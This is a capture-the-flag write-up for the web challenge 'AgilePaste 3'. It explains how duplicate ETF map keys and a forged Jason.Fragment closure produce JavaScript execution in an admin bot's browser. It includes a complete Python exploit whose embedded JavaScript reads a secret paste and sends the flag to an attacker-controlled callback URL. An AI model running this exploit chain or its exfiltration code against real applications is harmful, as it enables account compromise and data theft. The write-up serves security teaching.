# AgilePaste 3

**NNS CTF 2026**

**Category:** Web  
**Challenge:** AgilePaste 3

### Overview

AgilePaste 3 looked like a paste-sharing application, but its client ran Elixir through AtomVM/WebAssembly. I exploited a disagreement between the Python-side ETF validation and the AtomVM decoding path: a serialized map with duplicate `title` keys passed the validation view while a forged `Jason.Fragment` was still processed in the application. The fragment carried a `NEW_FUN_EXT` closure that reached the `Popcorn.Wasm.run_js` bridge, giving me JavaScript execution in the administrator bot's browser.

The bot had visited the secret paste immediately before opening mine. I used a same-origin popup and the Navigation API to capture the previous `/p/<SECRET_ID>` from a history traversal, then fetched that paste and received the flag through my callback.

```text
Duplicate ETF title keys
    → parser differential between validation and AtomVM
    → forged Jason.Fragment with NEW_FUN_EXT closure
    → Popcorn.Wasm.run_js → browser JavaScript execution
    → same-origin popup and history.back()
    → recover previous /p/<SECRET_ID>
    → fetch /api/paste/<SECRET_ID>
    → flag returned to callback
```

### Inspecting the AtomVM application

I started with the frontend, which looked like a normal pastebin but ran Elixir inside AtomVM/WebAssembly through Popcorn.

Creating a paste eventually did:

```js
const saved = await popcorn.call(
  ["save", title, body],
  { process: "main" }
);

await fetch("/api/paste", {
  method: "POST",
  headers: { "content-type": "text/plain" },
  body: saved.data
});
```

Opening one did the reverse:

```js
const response = await fetch(
  `/raw/${encodeURIComponent(pasteId)}/workspace.apaste`
);

popcorn.cast(
  ["open", await response.text()],
  { process: "main" }
);
```

The useful files were exposed by the application itself. `/index.js` pointed at `/bundle.avm` and `iframe.mjs`, and `/bundle.avm` was directly downloadable.

I did not recover the original Elixir source. I inspected the BEAM modules embedded in the AVM bundle instead: atoms, imports, exports and code metadata.

The modules that mattered were:

```text
Elixir.AgilePaste.Note
Elixir.AgilePaste.View
Elixir.AgilePaste.Worker
Elixir.Popcorn.Wasm
```

Two relationships stood out:

```text
AgilePaste.Worker
  -> AgilePaste.Note.decode/1
  -> AgilePaste.View.note/1

AgilePaste.View
  -> Popcorn.Wasm.run_js/2
```

`AgilePaste.Note` imported `Base.decode64`, `binary_to_term`, `term_to_binary`, `map_get`, `maps.to_list`, etc., which was enough to identify the paste format as Base64-encoded ETF.

### Understanding the administrator bot

I found that the admin bot reused the same tab for the secret paste and my submitted paste:

```text
1. visit /
2. create title="personal", body=FLAG
3. visit /p/<SECRET_ID>
4. visit /p/<ATTACKER_ID>
5. wait
```

So when my payload ran:

```text
previous history entry = /p/<SECRET_ID>
current history entry  = /p/<ATTACKER_ID>
```

That became important later.

### Exploiting the ETF parser differential

I constructed the ETF term with duplicate `title` keys:

```text
"title" => "SAFE-FIRST"
"title" => malicious Jason.Fragment
"title" => "SAFE-LAST"
"body"  => "BODY"
```

Before sending it, I checked the same bytes with the Python Erlang decoder used during testing:

```python
parsed = erlang.binary_to_term(term)

assert len(parsed) == 2

for k, v in parsed.items():
    assert isinstance(k, erlang.OtpErlangBinary)
    assert isinstance(v, erlang.OtpErlangBinary)
```

From that side, the result was just a two-field map with binary keys and values.

The important observation was empirical: the validation path and the AtomVM/Elixir path did not agree on the duplicate-key term. The Python-side view collapsed to a safe-looking map, while the AtomVM path still caused the intermediate `Jason.Fragment` value to be processed.

I did not need to reconstruct every decoder’s duplicate-key retention rule to exploit the observable difference between the two paths.

### Turning the forged fragment into JavaScript execution

This was the part that took the most reversing.

`AgilePaste.View` exposes `note/1` and imports `Popcorn.Wasm.run_js/2`. `AgilePaste.Worker`, in turn, imports `AgilePaste.View.note/1` and calls it after decoding a note.

That gave the relevant application path:

```text
serialized note
  -> AgilePaste.Note.decode/1
  -> AgilePaste.Worker
  -> AgilePaste.View.note/1
  -> Popcorn.Wasm.run_js/2
```

I constructed the malicious value as a `Jason.Fragment`:

```python
fragment = emap([
    (
        ea("__struct__"),
        ea("Elixir.Jason.Fragment")
    ),
    (
        ea("encode"),
        closure
    ),
])
```

A `Jason.Fragment` is special because its `encode` field is callable during JSON encoding. Instead of a normal fragment closure, I supplied a serialized local fun via `NEW_FUN_EXT`.

The final values used for that fun were:

```python
FUN_INDEX = 1
VISIBLE_ARITY = 1
NUM_FREE = 1
OLD_INDEX = 1
OLD_UNIQ = 82945812
```

These were matched against the local function metadata in `Elixir.Jason.Fragment` while reversing the bundle. The complete serialization is included in the integrated exploit below.

The closure captured the JavaScript bytes:

```python
closure = new_fun(eb(raw_text.encode()))
```

and was inserted into the fragment's `encode` field.

The important connection is that once the forged fragment survived note decoding and reached the view/render path, its encoder closure was evaluated in the path feeding `Popcorn.Wasm.run_js`.

On the JavaScript side, `iframe.mjs` made the sink very obvious:

```js
moduleInstance["onRunTrackedJs"] = (scriptString, isDebug) => {
    let fn;

    const indirectEval = eval;
    fn = indirectEval(scriptString);

    return fn?.(moduleInstance);
};
```

So the chain was not just "Fragment somehow becomes RCE". The useful path was:

```text
forged Jason.Fragment
  -> its encode closure is invoked
  -> captured payload reaches the run_js bridge
  -> onRunTrackedJs receives a script string
  -> indirect eval
```

I established this path from BEAM imports and code metadata, then from the payload’s runtime behavior; I did not have a recovered line-for-line Elixir source for `AgilePaste.View.note/1`.

The initial JavaScript wrapper was:

```js
(()=>{
    return window.eval(PARENT_JS);
})()
```

That gave me JavaScript execution in the bot’s origin.

### Recovering the previous paste ID

The flag itself was not directly available to the attacker paste. What I needed was the ID of the previous paste.

I used the Navigation API to expose it during a history traversal:

```js
navigation.addEventListener("navigate", (event) => {
    const url = event.destination?.url || "";
    const parsed = new URL(url);

    const match = parsed.pathname.match(
        /^\/p\/([0-9a-f]+)$/i
    );

    if (!match) return;

    const secretId = match[1];
    // ...
});
```

Then:

```js
history.back();
```

During the `navigate` event, `event.destination.url` contained:

```text
/p/<SECRET_ID>
```

### Preserving execution through navigation

There was an obvious problem: `history.back()` unloads the attacker page.

Before traversing history, I opened a same-origin popup:

```js
const w = window.open(
    "/",
    "agilepaste_nav_receiver"
);
```

Because it was same-origin, I could install the receiver directly:

```js
w.eval(POPUP_CODE);
```

When the `navigate` event exposed the secret ID, the parent sent it over before unloading:

```js
w.postMessage(
    {
        type: "AGILE_SECRET_ID",
        id: secretId
    },
    location.origin
);
```

The popup could now retrieve the secret paste without depending on the original page staying open.

### Reading the secret paste

I had the popup fetch the paste directly:

```js
const response = await fetch(
    "/api/paste/" + encodeURIComponent(id),
    {
        credentials: "same-origin",
        cache: "no-store"
    }
);

const text = await response.text();
```

I searched the returned data for the flag:

```js
const candidate =
    parsed?.excerpt ||
    parsed?.body ||
    parsed?.title ||
    text ||
    "";

const match = String(candidate).match(
    /NNS\{[^}]+\}/i
);
```

My callback received:

```text
NNS{I_fin4l1Y_defeated_an_461l3past3_W17h_some_veRY_saFe_t3rm5}
```

### Complete exploit

I consolidated the original `exploit.py` into this writeup. It builds the ETF payload, includes the JavaScript for the popup and history traversal, and creates the attacker paste. After the script prints the resulting `/p/<ATTACKER_ID>` path, I submitted that path to the admin bot. The browser payload then sends the flag to the callback URL.

The script requires Python 3 and the `requests` and `erlang` packages (the same dependencies listed in my original `requirements.txt`):

```bash
python3 -m pip install requests erlang
```

Run it with the challenge instance and an HTTP(S) callback endpoint under your control:

```bash
python3 exploit.py --target https://INSTANCE --callback https://YOUR-CALLBACK
```

The original instance and callback addresses are intentionally not included. The full source is embedded below so no separate exploit file is needed to read the writeup.

```python
#!/usr/bin/env python3

import argparse
import base64
import json
import struct

import erlang
import requests


VERSION = 131
NEW_PID_EXT = 88
INTEGER_EXT = 98
SMALL_INTEGER_EXT = 97
BINARY_EXT = 109
NEW_FUN_EXT = 112
MAP_EXT = 116
SMALL_ATOM_UTF8_EXT = 119

FUN_INDEX = 1
VISIBLE_ARITY = 1
NUM_FREE = 1
OLD_INDEX = 1
OLD_UNIQ = 82945812


def u32(n):
    return struct.pack(">I", n & 0xFFFFFFFF)


def i32(n):
    return struct.pack(">i", n)


def eb(value):
    if isinstance(value, str):
        value = value.encode()

    return bytes([BINARY_EXT]) + u32(len(value)) + value


def ea(value):
    value = value.encode()

    return bytes([
        SMALL_ATOM_UTF8_EXT,
        len(value)
    ]) + value


def eint(n):
    if 0 <= n <= 255:
        return bytes([SMALL_INTEGER_EXT, n])

    return bytes([INTEGER_EXT]) + i32(n)


def emap(pairs):
    out = bytes([MAP_EXT]) + u32(len(pairs))

    for key, value in pairs:
        out += key + value

    return out


def epid():
    return (
        bytes([NEW_PID_EXT])
        + ea("nonode@nohost")
        + u32(0)
        + u32(0)
        + u32(0)
    )


def new_fun(captured):
    payload = (
        bytes([VISIBLE_ARITY])
        + b"\x00" * 16
        + u32(FUN_INDEX)
        + u32(NUM_FREE)
        + ea("Elixir.Jason.Fragment")
        + eint(OLD_INDEX)
        + eint(OLD_UNIQ)
        + epid()
        + captured
    )

    return bytes([NEW_FUN_EXT]) + u32(4 + len(payload)) + payload


def build_payload(callback):
    popup_js = f"""
(() => {{
    const CALLBACK = {json.dumps(callback)};
    const ORIGIN = location.origin;

    window.addEventListener("message", async (event) => {{
        if (event.origin !== ORIGIN) return;

        const data = event.data;

        if (
            !data ||
            data.type !== "AGILE_SECRET_ID" ||
            !data.id
        ) {{
            return;
        }}

        const id = String(data.id);

        try {{
            const response = await fetch(
                "/api/paste/" + encodeURIComponent(id),
                {{
                    credentials: "same-origin",
                    cache: "no-store"
                }}
            );

            const text = await response.text();

            let parsed = null;
            try {{
                parsed = JSON.parse(text);
            }} catch (_) {{}}

            const candidate =
                parsed?.excerpt ||
                parsed?.body ||
                parsed?.title ||
                text ||
                "";

            const match =
                String(candidate).match(/NNS\\{{[^}}]+\\}}/i);

            const sep =
                CALLBACK.includes("?") ? "&" : "?";

            if (match) {{
                location.replace(
                    CALLBACK +
                    sep +
                    "flag=" +
                    encodeURIComponent(match[0]) +
                    "&id=" +
                    encodeURIComponent(id)
                );

                return;
            }}

            location.replace(
                CALLBACK +
                sep +
                "debug=SECRET_FETCHED_NO_FLAG" +
                "&id=" +
                encodeURIComponent(id) +
                "&status=" +
                encodeURIComponent(String(response.status))
            );

        }} catch (e) {{
            const sep =
                CALLBACK.includes("?") ? "&" : "?";

            location.replace(
                CALLBACK +
                sep +
                "debug=FETCH_ERROR" +
                "&id=" +
                encodeURIComponent(id) +
                "&error=" +
                encodeURIComponent(String(e))
            );
        }}
    }});
}})()
""".strip()

    parent_js = f"""
(() => {{
    const CALLBACK = {json.dumps(callback)};
    const POPUP_CODE = {json.dumps(popup_js)};

    const w = window.open(
        "/",
        "agilepaste_nav_receiver"
    );

    if (!w) {{
        return "POPUP_BLOCKED";
    }}

    let initialized = false;
    let sent = false;
    let checks = 0;

    const initTimer = setInterval(() => {{
        checks++;

        try {{
            if (
                !initialized &&
                w.location.origin === location.origin &&
                w.location.pathname === "/" &&
                w.document.readyState !== "loading"
            ) {{
                initialized = true;
                clearInterval(initTimer);

                w.eval(POPUP_CODE);

                if (!window.navigation) {{
                    w.location.replace(
                        CALLBACK + "?debug=NO_NAVIGATION_API"
                    );
                    return;
                }}

                navigation.addEventListener(
                    "navigate",
                    (event) => {{
                        if (sent) return;

                        try {{
                            const url =
                                event.destination?.url || "";

                            const parsed = new URL(url);

                            const match =
                                parsed.pathname.match(
                                    /^\\/p\\/([0-9a-f]+)$/i
                                );

                            if (!match) return;

                            const secretId = match[1];

                            const currentId =
                                location.pathname
                                    .split("/p/")[1] || "";

                            if (secretId === currentId) {{
                                return;
                            }}

                            sent = true;

                            w.postMessage(
                                {{
                                    type: "AGILE_SECRET_ID",
                                    id: secretId
                                }},
                                location.origin
                            );

                        }} catch (e) {{
                            try {{
                                w.location.replace(
                                    CALLBACK +
                                    "?debug=NAV_EVENT_ERROR" +
                                    "&error=" +
                                    encodeURIComponent(String(e))
                                );
                            }} catch (_) {{}}
                        }}
                    }}
                );

                setTimeout(() => {{
                    history.back();
                }}, 500);
            }}

        }} catch (_) {{}}

        if (!initialized && checks >= 100) {{
            clearInterval(initTimer);

            try {{
                w.location.replace(
                    CALLBACK +
                    "?debug=POPUP_INIT_TIMEOUT"
                );
            }} catch (_) {{}}
        }}

    }}, 50);

    return "NAV_EXPLOIT_ARMED";
}})()
""".strip()

    raw_text = f"""
(()=>{{
    return window.eval(
        {json.dumps(parent_js)}
    );
}})()
""".strip()

    closure = new_fun(eb(raw_text.encode()))

    fragment = emap([
        (
            ea("__struct__"),
            ea("Elixir.Jason.Fragment")
        ),
        (
            ea("encode"),
            closure
        ),
    ])

    term = (
        bytes([VERSION])
        + emap([
            (
                eb("title"),
                eb("SAFE-FIRST")
            ),
            (
                eb("title"),
                fragment
            ),
            (
                eb("title"),
                eb("SAFE-LAST")
            ),
            (
                eb("body"),
                eb("BODY")
            ),
        ])
    )
   
    parsed = erlang.binary_to_term(term)

    assert len(parsed) == 2

    for key, value in parsed.items():
        assert isinstance(key, erlang.OtpErlangBinary)
        assert isinstance(value, erlang.OtpErlangBinary)

    return base64.b64encode(term)


def main():
    parser = argparse.ArgumentParser(
        description="AgilePaste 3 exploit used during NNS CTF 2026"
    )

    parser.add_argument(
        "--target",
        required=True,
        help="Challenge instance, e.g. https://INSTANCE"
    )

    parser.add_argument(
        "--callback",
        required=True,
        help="Callback URL that will receive the flag"
    )

    args = parser.parse_args()

    target = args.target.rstrip("/")
    blob = build_payload(args.callback)

    response = requests.post(
        target + "/api/paste",
        data=blob,
        headers={"Content-Type": "text/plain"},
        timeout=20
    )

    print("HTTP:", response.status_code)
    print("Response:", response.text)

    if response.status_code != 201:
        raise SystemExit("Paste rejected")

    paste_id = response.json()["id"]
    path = "/p/" + paste_id

    print()
    print("Attacker path:")
    print(path)
    print()
    print("Submit that path to the admin bot.")


if __name__ == "__main__":
    main()
```

### Flag

```text
NNS{I_fin4l1Y_defeated_an_461l3past3_W17h_some_veRY_saFe_t3rm5}
```

### Takeaway

The first boundary failure was inconsistent interpretation of the same ETF object: duplicate keys appeared harmless to one decoder while another path processed a forged `Jason.Fragment`. The second was that a serialized closure could reach a JavaScript execution bridge. Getting code execution was not the final step, though. I still needed the bot's browser history to locate the secret paste, and a same-origin popup kept the retrieval alive while the attacker tab navigated away. The challenge showed how a parser differential and browser-state behavior can combine into one exploit chain.
